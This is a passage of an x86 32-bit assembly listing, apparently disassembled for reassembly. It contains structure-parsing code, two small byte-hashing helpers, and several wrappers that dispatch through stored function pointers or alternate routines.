.L25bb:
    mov eax, dword ptr [edi]
.L25bd:
    mov dword ptr [ebx + 0x24], eax
.L25c0:
    test eax, eax
.L25c2:
    jne short .L2640
.L25c4:
    mov eax, 5
.L25c9:
    add edi, eax
.L25cb:
    mov eax, dword ptr [edi]
.L25cd:
    mov dword ptr [ebx + 0x2c], eax
.L25d0:
    test eax, eax
.L25d2:
    jne short .L2608
.L25d4:
    movzx eax, byte ptr [edi + 5]
.L25d8:
    mov dword ptr [esi + 0x128], eax
.L25de:
    test eax, eax
.L25e0:
    je short .L25fb
.L25e2:
    mov edx, 6
.L25e7:
    add edx, edi
.L25e9:
    mov dword ptr [esp + 4], eax
.L25ed:
    mov dword ptr [esp], edx
.L25f0:
    call .L1610
.L25f5:
    mov dword ptr [esi + 0x12c], eax
.L25fb:
    add esp, 0x1c
.L25fe:
    mov eax, ebx
.L2600:
    pop ebx
.L2601:
    pop esi
.L2602:
    pop edi
.L2603:
    pop ebp
.L2604:
    ret
.L2605:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2608:
    mov dword ptr [esp + 4], eax
.L260c:
    lea eax, [edi + 4]
.L260f:
    mov dword ptr [esp], eax
.L2612:
    call .L1610
.L2617:
    mov edx, dword ptr [ebx + 0x2c]
.L261a:
    mov dword ptr [ebx + 0x30], eax
.L261d:
    test edx, edx
.L261f:
    je short .L25d4
.L2621:
    movzx eax, byte ptr [edi + edx + 4]
.L2626:
    add edx, 5
.L2629:
    mov dword ptr [esi + 0x128], eax
.L262f:
    test eax, eax
.L2631:
    jne short .L25e7
.L2633:
    add esp, 0x1c
.L2636:
    mov eax, ebx
.L2638:
    pop ebx
.L2639:
    pop esi
.L263a:
    pop edi
.L263b:
    pop ebp
.L263c:
    ret
.L263d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2640:
    mov dword ptr [esp + 4], eax
.L2644:
    lea eax, [edi + 4]
.L2647:
    mov dword ptr [esp], eax
.L264a:
    call .L1610
.L264f:
    mov dword ptr [ebx + 0x28], eax
.L2652:
    mov eax, dword ptr [ebx + 0x24]
.L2655:
    test eax, eax
.L2657:
    je .L25c4
.L265d:
    add eax, 4
.L2660:
    jmp .L25c9
.L2665:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2668:
    mov dword ptr [esp + 4], eax
.L266c:
    lea eax, [edi + 0xc]
.L266f:
    mov dword ptr [esp], eax
.L2672:
    call .L1610
.L2677:
    mov dword ptr [ebx + 0x20], eax
.L267a:
    mov eax, dword ptr [ebx + 0x1c]
.L267d:
    test eax, eax
.L267f:
    je .L25b4
.L2685:
    add eax, 0xc
.L2688:
    jmp .L25b9
.L268d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2690:
    mov dword ptr [esp + 4], eax
.L2694:
    lea eax, [ebp + 0x10]
.L2697:
    mov dword ptr [esp], eax
.L269a:
    call .L1610
.L269f:
    mov edi, dword ptr [ebx + 0xc]
.L26a2:
    mov dword ptr [ebx + 0x10], eax
.L26a5:
    test edi, edi
.L26a7:
    je .L2594
.L26ad:
    add edi, 0x10
.L26b0:
    jmp .L2599
.L26b5:
    nop
.L26b6:
    nop
.L26b7:
    nop
.L26b8:
    nop
.L26b9:
    nop
.L26ba:
    nop
.L26bb:
    nop
.L26bc:
    nop
.L26bd:
    nop
.L26be:
    nop
.L26bf:
    nop
.L26c0:
    movsx eax, byte ptr [esp + 8]
.L26c5:
    add eax, dword ptr [esp + 4]
.L26c9:
    mov edx, eax
.L26cb:
    shr eax, 8
.L26ce:
    add eax, edx
.L26d0:
    mov edx, eax
.L26d2:
    shl edx, 7
.L26d5:
    xor eax, edx
.L26d7:
    ret
.L26d8:
    nop
.L26d9:
    nop
.L26da:
    nop
.L26db:
    nop
.L26dc:
    nop
.L26dd:
    nop
.L26de:
    nop
.L26df:
    nop
.L26e0:
    movzx eax, byte ptr [esp + 8]
.L26e5:
    add eax, dword ptr [esp + 4]
.L26e9:
    mov edx, eax
.L26eb:
    shr eax, 8
.L26ee:
    add eax, edx
.L26f0:
    mov edx, eax
.L26f2:
    shl edx, 7
.L26f5:
    xor eax, edx
.L26f7:
    ret
.L26f8:
    nop
.L26f9:
    nop
.L26fa:
    nop
.L26fb:
    nop
.L26fc:
    nop
.L26fd:
    nop
.L26fe:
    nop
.L26ff:
    nop
.L2700:
    push ebx
.L2701:
    sub esp, 0x18
.L2704:
    mov ebx, dword ptr [esp + 0x20]
.L2708:
    call .L1210
.L270d:
    test eax, eax
.L270f:
    jne short .L271d
.L2711:
    movzx eax, word ptr [ebx + 0x90]
.L2718:
    test ax, ax
.L271b:
    jne short .L2740
.L271d:
    mov eax, dword ptr [esp + 0x28]
.L2721:
    mov dword ptr [esp + 4], eax
.L2725:
    mov eax, dword ptr [esp + 0x24]
.L2729:
    mov dword ptr [esp], eax
.L272c:
    call dword ptr [ebx + 0x8c]
.L2732:
    sub esp, 8
.L2735:
    add esp, 0x18
.L2738:
    pop ebx
.L2739:
    ret
.L273a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2740:
    mov edx, dword ptr [ebx + 0x94]
.L2746:
    mov dword ptr [esp + 8], eax
.L274a:
    mov eax, dword ptr [esp + 0x28]
.L274e:
    mov dword ptr [esp + 0xc], edx
.L2752:
    mov dword ptr [esp + 4], eax
.L2756:
    mov eax, dword ptr [esp + 0x24]
.L275a:
    mov dword ptr [esp], eax
.L275d:
    call .L55
.L2762:
    add esp, 0x18
.L2765:
    pop ebx
.L2766:
    ret
.L2767:
    nop
.L2768:
    nop
.L2769:
    nop
.L276a:
    nop
.L276b:
    nop
.L276c:
    nop
.L276d:
    nop
.L276e:
    nop
.L276f:
    nop
.L2770:
    push ebx
.L2771:
    sub esp, 0x28
.L2774:
    mov ebx, dword ptr [esp + 0x30]
.L2778:
    call .L1210
.L277d:
    test eax, eax
.L277f:
    jne short .L278d
.L2781:
    movzx eax, word ptr [ebx + 0xa8]
.L2788:
    test ax, ax
.L278b:
    jne short .L27d0
.L278d:
    mov eax, dword ptr [esp + 0x48]
.L2791:
    mov dword ptr [esp + 0x14], eax
.L2795:
    mov eax, dword ptr [esp + 0x44]
.L2799:
    mov dword ptr [esp + 0x10], eax
.L279d:
    mov eax, dword ptr [esp + 0x40]
.L27a1:
    mov dword ptr [esp + 0xc], eax
.L27a5:
    mov eax, dword ptr [esp + 0x3c]
.L27a9:
    mov dword ptr [esp + 8], eax
.L27ad:
    mov eax, dword ptr [esp + 0x38]
.L27b1:
    mov dword ptr [esp + 4], eax
.L27b5:
    mov eax, dword ptr [esp + 0x34]
.L27b9:
    mov dword ptr [esp], eax
.L27bc:
    call dword ptr [ebx + 0xa4]
.L27c2:
    sub esp, 0x18
.L27c5:
    add esp, 0x28
.L27c8:
    pop ebx
.L27c9:
    ret
.L27ca:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L27d0:
    mov edx, dword ptr [ebx + 0xac]
.L27d6:
    mov dword ptr [esp + 0x18], eax
.L27da:
    mov eax, dword ptr [esp + 0x48]
.L27de:
    mov dword ptr [esp + 0x1c], edx
.L27e2:
    mov dword ptr [esp + 0x14], eax
.L27e6:
    mov eax, dword ptr [esp + 0x44]
.L27ea:
    mov dword ptr [esp + 0x10], eax
.L27ee:
    mov eax, dword ptr [esp + 0x40]
.L27f2:
    mov dword ptr [esp + 0xc], eax
.L27f6:
    mov eax, dword ptr [esp + 0x3c]
.L27fa:
    mov dword ptr [esp + 8], eax
.L27fe:
    mov eax, dword ptr [esp + 0x38]
.L2802:
    mov dword ptr [esp + 4], eax
.L2806:
    mov eax, dword ptr [esp + 0x34]
.L280a:
    mov dword ptr [esp], eax
.L280d:
    call .L23
.L2812:
    add esp, 0x28
.L2815:
    pop ebx
.L2816:
    ret
.L2817:
    nop
.L2818:
    nop
.L2819:
    nop
.L281a:
    nop
.L281b:
    nop
.L281c:
    nop
.L281d:
    nop
.L281e:
    nop
.L281f:
    nop
.L2820:
    push ebx
.L2821:
    sub esp, 0x48
.L2824:
    mov ebx, dword ptr [esp + 0x50]
.L2828:
    call .L1210
.L282d:
    test eax, eax
.L282f:
    jne short .L283a
.L2831:
    movzx eax, word ptr [ebx + 0x78]
.L2835:
    test ax, ax
.L2838:
    jne short .L28a0
.L283a:
    mov eax, dword ptr [esp + 0x7c]
.L283e:
    mov dword ptr [esp + 0x28], eax
.L2842:
    mov eax, dword ptr [esp + 0x78]
.L2846:
    mov dword ptr [esp + 0x24], eax
.L284a:
    mov eax, dword ptr [esp + 0x74]
.L284e:
    mov dword ptr [esp + 0x20], eax
.L2852:
    mov eax, dword ptr [esp + 0x70]
.L2856:
    mov dword ptr [esp + 0x1c], eax
.L285a:
    mov eax, dword ptr [esp + 0x6c]
.L285e:
    mov dword ptr [esp + 0x18], eax
.L2862:
    mov eax, dword ptr [esp + 0x68]
.L2866:
    mov dword ptr [esp + 0x14], eax
.L286a:
    mov eax, dword ptr [esp + 0x64]
.L286e:
    mov dword ptr [esp + 0x10], eax
.L2872:
    mov eax, dword ptr [esp + 0x60]
.L2876:
    mov dword ptr [esp + 0xc], eax
.L287a:
    mov eax, dword ptr [esp + 0x5c]
.L287e:
    mov dword ptr [esp + 8], eax
.L2882:
    mov eax, dword ptr [esp + 0x58]
.L2886:
    mov dword ptr [esp + 4], eax
.L288a:
    mov eax, dword ptr [esp + 0x54]
.L288e:
    mov dword ptr [esp], eax
.L2891:
    call dword ptr [ebx + 0x74]
.L2894:
    sub esp, 0x2c
.L2897:
    add esp, 0x48
.L289a:
    pop ebx
.L289b:
    ret
.L289c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L28a0:
    mov edx, dword ptr [ebx + 0x7c]
.L28a3:
    mov dword ptr [esp + 0x2c], eax
.L28a7:
    mov eax, dword ptr [esp + 0x7c]
.L28ab:
    mov dword ptr [esp + 0x30], edx
.L28af:
    mov dword ptr [esp + 0x28], eax
.L28b3:
    mov eax, dword ptr [esp + 0x78]
.L28b7:
    mov dword ptr [esp + 0x24], eax
.L28bb:
    mov eax, dword ptr [esp + 0x74]
.L28bf:
    mov dword ptr [esp + 0x20], eax
.L28c3:
    mov eax, dword ptr [esp + 0x70]
.L28c7:
    mov dword ptr [esp + 0x1c], eax
.L28cb:
    mov eax, dword ptr [esp + 0x6c]
.L28cf:
    mov dword ptr [esp + 0x18], eax
.L28d3:
    mov eax, dword ptr [esp + 0x68]
.L28d7:
    mov dword ptr [esp + 0x14], eax
.L28db:
    mov eax, dword ptr [esp + 0x64]
.L28df:
    mov dword ptr [esp + 0x10], eax
.L28e3:
    mov eax, dword ptr [esp + 0x60]
.L28e7:
    mov dword ptr [esp + 0xc], eax
.L28eb:
    mov eax, dword ptr [esp + 0x5c]
.L28ef:
    mov dword ptr [esp + 8], eax
.L28f3:
    mov eax, dword ptr [esp + 0x58]
.L28f7:
    mov dword ptr [esp + 4], eax
.L28fb:
    mov eax, dword ptr [esp + 0x54]
.L28ff:
    mov dword ptr [esp], eax
.L2902:
    call .L41
.L2907:
    add esp, 0x48
.L290a:
    pop ebx
.L290b:
    ret
.L290c:
    nop
.L290d:
    nop
.L290e:
    nop
.L290f:
    nop
.L2910:
    push ebx
.L2911:
    sub esp, 0x18
.L2914:
    mov ebx, dword ptr [esp + 0x20]
.L2918:
    call .L1210
.L291d:
    test eax, eax
.L291f:
    jne short .L292d
.L2921:
    movzx eax, word ptr [ebx + 0xd8]
.L2928:
    test ax, ax
.L292b:
    jne short .L2950
.L292d:
    mov eax, dword ptr [esp + 0x28]
.L2931:
    mov dword ptr [esp + 4], eax
.L2935:
    mov eax, dword ptr [esp + 0x24]
.L2939:
    mov dword ptr [esp], eax
.L293c:
    call dword ptr [ebx + 0xd4]
.L2942:
    sub esp, 8
.L2945:
    add esp, 0x18
.L2948:
    pop ebx
.L2949:
    ret
.L294a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2950:
    mov edx, dword ptr [ebx + 0xdc]
.L2956:
    mov dword ptr [esp + 8], eax
.L295a:
    mov eax, dword ptr [esp + 0x28]
.L295e:
    mov dword ptr [esp + 0xc], edx
.L2962:
    mov dword ptr [esp + 4], eax
.L2966:
    mov eax, dword ptr [esp + 0x24]
.L296a:
    mov dword ptr [esp], eax
.L296d:
    call .L5f
.L2972:
    add esp, 0x18
.L2975:
    pop ebx
.L2976:
    ret
.L2977:
    nop
.L2978:
    nop
.L2979:
    nop
.L297a:
    nop
.L297b:
    nop
.L297c:
    nop
.L297d:
    nop
.L297e:
    nop
.L297f:
    nop
.L2980:
    push ebx
.L2981:
    sub esp, 0x28
.L2984:
    mov ebx, dword ptr [esp + 0x30]
.L2988:
    call .L1210
.L298d:
    test eax, eax
.L298f:
    jne short .L299d
.L2991:
    movzx eax, word ptr [ebx + 0x9c]
.L2998:
    test ax, ax
.L299b:
    jne short .L29d8
.L299d:
    mov eax, dword ptr [esp + 0x44]
.L29a1:
    mov dword ptr [esp + 0x10], eax
.L29a5:
    mov eax, dword ptr [esp + 0x40]
.L29a9:
    mov dword ptr [esp + 0xc], eax
.L29ad:
    mov eax, dword ptr [esp + 0x3c]
.L29b1:
    mov dword ptr [esp + 8], eax
.L29b5:
    mov eax, dword ptr [esp + 0x38]
.L29b9:
    mov dword ptr [esp + 4], eax
.L29bd:
    mov eax, dword ptr [esp + 0x34]
.L29c1:
    mov dword ptr [esp], eax
.L29c4:
    call dword ptr [ebx + 0x98]
.L29ca:
    sub esp, 0x14
.L29cd:
    add esp, 0x28
.L29d0:
    pop ebx
.L29d1:
    ret
.L29d2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L29d8:
    mov edx, dword ptr [ebx + 0xa0]
.L29de:
    mov dword ptr [esp + 0x14], eax
.L29e2:
    mov eax, dword ptr [esp + 0x44]
.L29e6:
    mov dword ptr [esp + 0x18], edx
.L29ea:
    mov dword ptr [esp + 0x10], eax
.L29ee:
    mov eax, dword ptr [esp + 0x40]
.L29f2:
    mov dword ptr [esp + 0xc], eax
.L29f6:
    mov eax, dword ptr [esp + 0x3c]
.L29fa:
    mov dword ptr [esp + 8], eax
.L29fe:
    mov eax, dword ptr [esp + 0x38]
.L2a02:
    mov dword ptr [esp + 4], eax
.L2a06:
    mov eax, dword ptr [esp + 0x34]
.L2a0a:
    mov dword ptr [esp], eax
.L2a0d:
    call .L37
.L2a12:
    add esp, 0x28
.L2a15:
    pop ebx
.L2a16:
    ret
.L2a17:
    nop
.L2a18:
    nop
.L2a19:
    nop
.L2a1a:
    nop
.L2a1b:
    nop
.L2a1c:
    nop
.L2a1d:
    nop
.L2a1e:
    nop
.L2a1f:
    nop
.L2a20:
    push ebx
.L2a21:
    sub esp, 0x28
.L2a24:
    mov ebx, dword ptr [esp + 0x30]
.L2a28:
    call .L1210
.L2a2d:
    test eax, eax
.L2a2f:
    jne short .L2a3d
.L2a31:
    movzx eax, word ptr [ebx + 0x84]
.L2a38:
    test ax, ax
.L2a3b:
    jne short .L2a78
.L2a3d:
    mov eax, dword ptr [esp + 0x44]
.L2a41:
    mov dword ptr [esp + 0x10], eax
.L2a45:
    mov eax, dword ptr [esp + 0x40]
.L2a49:
    mov dword ptr [esp + 0xc], eax
.L2a4d:
    mov eax, dword ptr [esp + 0x3c]
.L2a51:
    mov dword ptr [esp + 8], eax
.L2a55:
    mov eax, dword ptr [esp + 0x38]
.L2a59:
    mov dword ptr [esp + 4], eax
.L2a5d:
    mov eax, dword ptr [esp + 0x34]
.L2a61:
    mov dword ptr [esp], eax
.L2a64:
    call dword ptr [ebx + 0x80]
.L2a6a:
    sub esp, 0x14
.L2a6d:
    add esp, 0x28
.L2a70:
    pop ebx
.L2a71:
    ret
.L2a72:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2a78:
    mov edx, dword ptr [ebx + 0x88]
.L2a7e:
    mov dword ptr [esp + 0x14], eax
.L2a82:
    mov eax, dword ptr [esp + 0x44]
.L2a86:
    mov dword ptr [esp + 0x18], edx
.L2a8a:
    mov dword ptr [esp + 0x10], eax
.L2a8e:
    mov eax, dword ptr [esp + 0x40]
.L2a92:
    mov dword ptr [esp + 0xc], eax
.L2a96:
    mov eax, dword ptr [esp + 0x3c]
.L2a9a:
    mov dword ptr [esp + 8], eax
.L2a9e:
    mov eax, dword ptr [esp + 0x38]
.L2aa2:
    mov dword ptr [esp + 4], eax
.L2aa6:
    mov eax, dword ptr [esp + 0x34]
.L2aaa:
    mov dword ptr [esp], eax
.L2aad:
    call .L4b
.L2ab2:
    add esp, 0x28
.L2ab5:
    pop ebx
.L2ab6:
    ret
.L2ab7:
    nop
.L2ab8:
    nop
.L2ab9:
    nop
.L2aba:
    nop
.L2abb:
    nop
.L2abc:
    nop
.L2abd:
    nop
.L2abe:
    nop
.L2abf:
    nop
.L2ac0:
    push ebx
.L2ac1:
    sub esp, 0x18
.L2ac4:
    mov ebx, dword ptr [esp + 0x20]
.L2ac8:
    call .L1210
.L2acd:
    test eax, eax
.L2acf:
    jne short .L2add
.L2ad1:
    movzx eax, word ptr [ebx + 0xe4]
.L2ad8:
    test ax, ax
.L2adb:
    jne short .L2b00
.L2add:
    mov eax, dword ptr [esp + 0x28]
.L2ae1:
    mov dword ptr [esp + 4], eax
.L2ae5:
    mov eax, dword ptr [esp + 0x24]
.L2ae9:
    mov dword ptr [esp], eax
.L2aec:
    call dword ptr [ebx + 0xe0]
.L2af2:
    sub esp, 8
.L2af5:
    add esp, 0x18
.L2af8:
    pop ebx
.L2af9:
    ret
.L2afa:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2b00:
    mov edx, dword ptr [ebx + 0xe8]
.L2b06:
    mov dword ptr [esp + 8], eax
.L2b0a:
    mov eax, dword ptr [esp + 0x28]
.L2b0e:
    mov dword ptr [esp + 0xc], edx
.L2b12:
    mov dword ptr [esp + 4], eax
.L2b16:
    mov eax, dword ptr [esp + 0x24]
.L2b1a:
    mov dword ptr [esp], eax
.L2b1d:
    call .L69
.L2b22:
    add esp, 0x18
.L2b25:
    pop ebx
.L2b26:
    ret
.L2b27:
    nop
.L2b28:
    nop
.L2b29:
    nop
.L2b2a:
    nop
.L2b2b:
    nop
.L2b2c:
    nop
.L2b2d:
    nop
.L2b2e:
    nop
.L2b2f:
    nop

/* trailing constant table: 16 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00
